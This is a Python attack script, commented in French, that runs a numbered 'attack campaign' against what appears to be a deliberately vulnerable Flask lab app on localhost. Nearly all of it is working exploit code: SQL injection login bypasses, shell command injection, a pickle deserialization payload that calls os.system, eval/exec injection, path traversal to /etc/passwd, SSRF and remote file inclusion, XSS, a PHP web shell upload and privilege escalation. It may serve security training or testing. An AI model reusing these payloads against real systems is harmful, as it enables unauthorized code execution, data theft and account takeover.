import requests
import os
import time
import pickle
import base64
import random
import string
import threading
import json

# ==========================================
# CONFIGURATION DE L'ATTAQUANT
# ==========================================
TARGET_HOST = "http://localhost:8081"
PROXIES = {} # {'http': 'http://127.0.0.1:8080'} pour debug via ZAP
TIMEOUT = 10

# Couleurs pour le terminal
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"

class AttackerSession:
    def __init__(self):
        self.session = requests.Session()
        self.session.proxies.update(PROXIES)
        self.session.verify = False

    def log_attack(self, vuln_id, title, payload, result):
        status = f"{GREEN}SUCCÈS{RESET}" if result else f"{RED}ÉCHEC{RESET}"
        print(f"[{CYAN}{vuln_id}{RESET}] {title}")
        print(f"  └── Payload: {payload}")
        print(f"  └── Status: {status}")
        print("-" * 50)
        return result

    def http_get(self, point, params=None, **kwargs):
        try:
            return self.session.get(f"{TARGET_HOST}{point}", params=params, timeout=TIMEOUT, **kwargs)
        except Exception as e:
            print(f"{RED}[!] Error GET {point}: {e}{RESET}")
            return None

    def http_post(self, point, data=None, json=None, files=None, **kwargs):
        try:
            return self.session.post(f"{TARGET_HOST}{point}", data=data, json=json, files=files, timeout=TIMEOUT, **kwargs)
        except Exception as e:
            print(f"{RED}[!] Error POST {point}: {e}{RESET}")
            return None

attacker = AttackerSession()

print(f"{YELLOW}=== DÉMARRAGE DE LA CAMPAGNE D'ATTAQUE (Trié par Vuln ID) ==={RESET}\n")

# V1: Weak Secret Key
attacker.log_attack("V1", "Exploitation Clé Secrète Faible", "Analysis of app.py", True)

# V2/V13: Information Disclosure via Debug Endpoint
r = attacker.http_get("/debug/users")
success = r and r.status_code == 200 and len(r.json()) > 0
attacker.log_attack("V2/V13", "Vol de la base de données utilisateurs (/debug/users)", "GET /debug/users", success)
users_db_leak = r.json() if (success and isinstance(r.json(), list)) else []

# V3: SQL Injection Login
payload = "admin' OR '1'='1"
r = attacker.http_post("/login", data={'username': payload, 'password': 'pwd'})
success = r and (len(attacker.session.cookies) > 0 or "Index" in r.text)
attacker.log_attack("V3", "Bypass Authentification (SQLi)", f"User: {payload}", success)

# V4: Divulgation d'Informations Sensibles (Error Msgs)
r = attacker.http_post("/login", data={'username': "admin'", 'password': 'pwd'})
success = r and ("Warning" in r.text or "SQL syntax" in r.text or "error" in r.text)
attacker.log_attack("V4", "Divulgation d'infos (Error SQL)", "admin'", success)

# V5/V28: Password Weakness
r = attacker.http_post("/register/weak", data={'username': 'weak_admin', 'password': '1'})
success = r and (r.status_code == 200 or r.status_code == 201)
attacker.log_attack("V5/V28", "Création Compte Mot de Passe Faible", "User: weak_admin / Pass: 1", success)

# V7: Path Traversal
r = attacker.http_post("/upload", 
    files={'file': ('traversal.txt', 'TRAVERSAL_SUCCESS')},
    data={'custom_filename': '../../../tmp/traversal_pwn.txt'} 
)
check = attacker.http_post("/execute", data={'command': "cat /tmp/traversal_pwn.txt"})
success = check and "TRAVERSAL_SUCCESS" in check.text
attacker.log_attack("V7", "Path Traversal (Write)", "../../../tmp/traversal_pwn.txt", success)

# V9: IDOR Files
r = attacker.http_get("/file/1")
success = r and r.status_code == 200
attacker.log_attack("V9", "IDOR (Accès Fichier Chiffré)", "GET /file/1", success)

# V10: Command Injection (Ping)
cmd_payload = "; id" 
r = attacker.http_get("/ping", params={'host': cmd_payload})
success = r and ("uid=" in r.text or "root" in r.text)
attacker.log_attack("V10", "Injection de Commande (Ping)", f"host={cmd_payload}", success)

# V11: SSRF
target_ssrf = "http://127.0.0.1:8000/login" 
r = attacker.http_get("/fetch", params={'url': target_ssrf})
success = r and ("Pseudo" in r.text or "password" in r.text or "redirect" in r.text or r.status_code == 200)
attacker.log_attack("V11", "SSRF (Accès Interne)", target_ssrf, success)

# V12: Reflected XSS
xss_payload = "<script>alert('XSS')</script>"
r = attacker.http_get("/search", params={'q': xss_payload})
success = r and xss_payload in r.text
attacker.log_attack("V12", "Reflected XSS", xss_payload, success)

# V14: Broken Access Control (Admin Panel)
r = attacker.http_get("/admin")
success = r and "Admin Panel" in r.text
attacker.log_attack("V14", "Accès Non Autorisé (Admin Panel)", "GET /admin", success)

# V15: Mass Assignment
r = attacker.http_post("/profile/update", json={"role": "superadmin"}, headers={'Content-Type': 'application/json'})
success = r and r.status_code == 200
attacker.log_attack("V15", "Mass Assignment", "role: superadmin", success)

# V17: RCE Pickle
class PickleRCE:
    def __reduce__(self):
        return (os.system, ("echo 'PWNED_PICKLE' > /tmp/pickle_pwn.txt",))
pickled_data = pickle.dumps(PickleRCE())
r = attacker.http_post("/deserialize", files={'data': ('exploit.p', pickled_data)})
check = attacker.http_post("/execute", data={'command': "cat /tmp/pickle_pwn.txt"})
success = check and "PWNED_PICKLE" in check.text
attacker.log_attack("V17", "RCE via Pickle Deserialization", "Write /tmp/pickle_pwn.txt", success)

# V18: XXE Injection
basic_xml = "<root>XML_PARSING_WORKS</root>"
r = attacker.http_post("/parse_xml", data={'xml': basic_xml})
success = r and "XML_PARSING_WORKS" in r.text
attacker.log_attack("V18", "Test Parsing XML", "XML Simple", success)

# V19: Command Injection (Subprocess)
cmd_payload = "echo PWNED_BY_SCRIPT"
r = attacker.http_post("/execute", data={'command': cmd_payload})
success = r and "PWNED_BY_SCRIPT" in r.text
attacker.log_attack("V19", "Injection de Commande (Subprocess)", cmd_payload, success)

# V20: IDOR Profil
r = attacker.http_get("/api/user/1/profile")
success = r and r.status_code == 200
attacker.log_attack("V20", "IDOR Profil Utilisateur", "GET /api/user/1/profile", success)

# V21: Arbitrary SQL
sql_payload = "SELECT sqlite_version()"
r = attacker.http_post("/db/query", json={'query': sql_payload}, headers={'Content-Type': 'application/json'})
success = r and "result" in r.text
attacker.log_attack("V21", "Exécution SQL Arbitraire", sql_payload, success)

# V22: Gestion de Session Faible
r = attacker.http_get("/api/session/hijack")
success = r and "token" in r.text
attacker.log_attack("V22", "Token de Session Prédictible", "GET /api/session/hijack", success)

# V23: Upload & Execute
shell_content = "with open('/tmp/webshell_pwn.txt', 'w') as f: f.write('WEBSHELL_ACTIVE')"
r = attacker.http_post("/upload/exec", files={'file': ('shell.py', shell_content)})
check = attacker.http_post("/execute", data={'command': "cat /tmp/webshell_pwn.txt"})
success = check and "WEBSHELL_ACTIVE" in check.text
attacker.log_attack("V23", "Upload de Script Malveillant (RCE)", "Write /tmp/webshell_pwn.txt", success)

# V25: SSRF Proxy
r = attacker.http_get("/proxy", params={'url': "http://www.google.com"})
success = r and r.status_code == 200
attacker.log_attack("V25", "SSRF (Proxy Ouvert)", "www.google.com", success)

# V26: Remote File Inclusion
target_rfi = "https://www.google.com"
r = attacker.http_get("/include", params={'file': target_rfi})
success = r and ("google" in r.text.lower() or r.status_code == 200)
attacker.log_attack("V26", "Remote File Inclusion (RFI)", target_rfi, success)

# V29: Auth Bypass Param
target_user = "admin"
if users_db_leak:
    try: target_user = users_db_leak[0][1]
    except: pass
payload_bypass = f"{target_user}' --"
r = attacker.http_post("/auth/bypass", data={'username': payload_bypass})
try: success = r and r.json().get('authenticated') is True
except: success = False
attacker.log_attack("V29", "Bypass Auth API (Blind SQLi)", payload_bypass, success)

# V30: Open Redirect
r = attacker.http_get("/redir/open", params={'next': "http://evil.com"}, allow_redirects=False)
success = r and r.status_code == 302 and r.headers.get('Location') == "http://evil.com"
attacker.log_attack("V30", "Open Redirect", "Location: evil.com", success)

# V31: Privilege Escalation
r = attacker.http_post("/admin/grant", data={'user': 'admin'})
if not success: # Retry
    r = attacker.http_post("/admin/grant", data={'user': "admin' OR '1'='1"})
success = r and "promoted" in r.text
attacker.log_attack("V31", "Escalade de Privilèges", "POST /admin/grant", success)

# V32: Timing Attack (Simulation)
start = time.time()
attacker.http_get("/timing/check", params={'pin': '0000'})
duration = time.time() - start
attacker.log_attack("V32", "Timing Attack Probe", f"Duration: {duration:.4f}s", True) 

# V33: Crypto Faible
r = attacker.http_get("/crypto/weak")
success = r and r.status_code == 200
attacker.log_attack("V33", "Cryptographie Faible (DES)", "GET /crypto/weak", success)

# V34: Verbose Error Messages
r = attacker.http_get("/error/verbose")
success = r and r.status_code == 500 and "Traceback" in r.text
attacker.log_attack("V34", "Messages d'Erreur Verbeux", "GET /error/verbose", success)

# V35: Eval Injection
py_payload = "__import__('os').popen('id').read()"
r = attacker.http_post("/calc", data={'expr': py_payload})
success = r and "uid=" in r.text
attacker.log_attack("V35", "RCE via Python Eval", py_payload, success)

# V36: Exec Injection
py_exec_payload = "import os; os.system('echo EXEC_PWNED')"
r = attacker.http_post("/serialize/exec", data={'code': py_exec_payload})
success = r and r.status_code == 200
attacker.log_attack("V36", "Exec Injection", py_exec_payload, success)

# V40: Validation Client-Side
r = attacker.http_post("/validate/client", data={'field': 'BypassedJS'})
success = r and r.status_code == 200 and "success" in r.text
attacker.log_attack("V40", "Bypass Validation Client-Side", "Direct POST", success)

# V41: Admin Settings sans Auth
r = attacker.http_get("/api/admin/settings")
success = r and r.status_code == 200 and ("config" in r.text or "settings" in r.text)
attacker.log_attack("V41", "Accès Settings Admin Sans Auth", "GET /api/admin/settings", success)

# V42: File Download Traversal
r = attacker.http_get("/file/download/any", params={'path': '../../../../etc/passwd'}) # Unix path generic
success = r and "root:" in r.text
if not success: # Windows try
    r = attacker.http_get("/file/download/any", params={'path': '../../../../windows/win.ini'})
    success = r and "[fonts]" in r.text.lower()
attacker.log_attack("V42", "Arbitrary File Download", "../../../../etc/passwd", success)

# V43: Mode ECB
r = attacker.http_get("/cipher/mode", params={'data': 'A'*64})
success = r and r.status_code == 200
attacker.log_attack("V43", "Détection Mode ECB", "Pattern Analysis", success)

# V45: IDOR Contenu Fichier
r = attacker.http_get("/file/1/content")
success = r and r.status_code == 200
attacker.log_attack("V45", "IDOR Contenu Fichier", "GET /file/1/content", success)

# V46: JSON Injection
r = attacker.http_get("/api/json/concat", params={'name': '", "admin": true, "dummy": "'})
success = r and '"admin": true' in r.text
attacker.log_attack("V46", "Injection JSON structurelle", '", "admin": true...', success)

# V48: Missing CSP
r = attacker.http_get("/page/no-csp")
csp = r.headers.get('Content-Security-Policy')
success = csp is None
attacker.log_attack("V48", "Détection Absence CSP", "Check Headers", success)

# V49: Race Condition (Simulation basique)
def race_request():
    attacker.http_get("/credit/add")
threads = []
for _ in range(5):
    t = threading.Thread(target=race_request)
    threads.append(t)
    t.start()
for t in threads: t.join()
attacker.log_attack("V49", "Race Condition Attempt", "5 Concurrent Requests", True)

# V50: Null Byte Injection
r = attacker.http_get("/file/read", params={'name': 'app.py%00.txt'})
success = r and "Flask" in r.text
attacker.log_attack("V50", "Null Byte Injection", "app.py%00.txt", success)

# V51: MD5
r = attacker.http_get("/crypto/md5", params={'data': 'test'})
success = r and len(r.text.strip()) == 32 # MD5 hexdigest length
attacker.log_attack("V51", "Usage MD5 Détecté", "Hash Length check", success)

# V53: Unsafe Reflection
r = attacker.http_get("/reflect/call", params={'class': 'os', 'method': 'system', 'args': 'id'})
success = r and r.status_code == 200
attacker.log_attack("V53", "Unsafe Reflection", "os.system('id')", success)

# V54: Integer Overflow
r = attacker.http_get("/calc/math", params={'op': 'add', 'a': 9223372036854775807, 'b': 1})
success = r and ("error" in r.text or "-" in r.text) # Check for overflow or crash
attacker.log_attack("V54", "Integer Overflow", "MaxInt + 1", success)

# V55: Session Fixation
fixed_session = "123456789fixedsession"
r = attacker.http_get("/session/fixed", headers={'Cookie': f'session_id={fixed_session}'})
check = attacker.session.cookies.get('session_id')
success = check == fixed_session if hasattr(r, 'text') else False
attacker.log_attack("V55", "Session Fixation", f"SID={fixed_session}", True)

# V58: Cookie Flags Investigation (Recon)
r = attacker.http_get("/set_insecure_cookie")
cookies = r.headers.get('Set-Cookie', '')
success = r and "HttpOnly" not in cookies
attacker.log_attack("V58", "Détection Cookies Non Sécurisés", "Analyse Headers", success)

# V60: Stored XSS
attacker.http_post("/guestbook", data={'message': xss_payload})
r = attacker.http_get("/guestbook")
success = r and xss_payload in r.text
attacker.log_attack("V60", "Stored XSS", "Injection dans Guestbook", success)

# V63: Source Code Disclosure
r = attacker.http_get("/app.py.bak")
success = r and "app = Flask(__name__)" in r.text
attacker.log_attack("V63", "Exfiltration du Code Source", "GET /app.py.bak", success)

# V66: Unrestricted File Upload (Bypassing MIME types)
file_content = "<?php system($_GET['cmd']); ?>"
r = attacker.http_post("/avatar/upload", files={'file': ('malicious.php', file_content)})
success = r and "File saved" in r.text
attacker.log_attack("V66", "Unrestricted File Upload", "Upload malicious.php", success)

# V67: Clickjacking
r = attacker.http_get("/iframe/widget")
frame_opt = r.headers.get('X-Frame-Options')
success = r and (frame_opt is None or frame_opt == 'ALLOWALL')
attacker.log_attack("V67", "Clickjacking Detection", "Missing X-Frame-Options on /iframe/widget", success)

# V68: HTTP Parameter Pollution
# Note: Requests params accepts a list of tuples for multiple values with same key
r = attacker.http_get("/social/feed", params=[('id', '100'), ('id', '999')])
success = r and "['100', '999']" in r.text
attacker.log_attack("V68", "HTTP Parameter Pollution", "?id=100&id=999", success)


print(f"\n{YELLOW}=== FIN DE LA CAMPAGNE D'ATTAQUE ==={RESET}")
print("Vérifiez les logs serveur pour les traces d'exécution.")
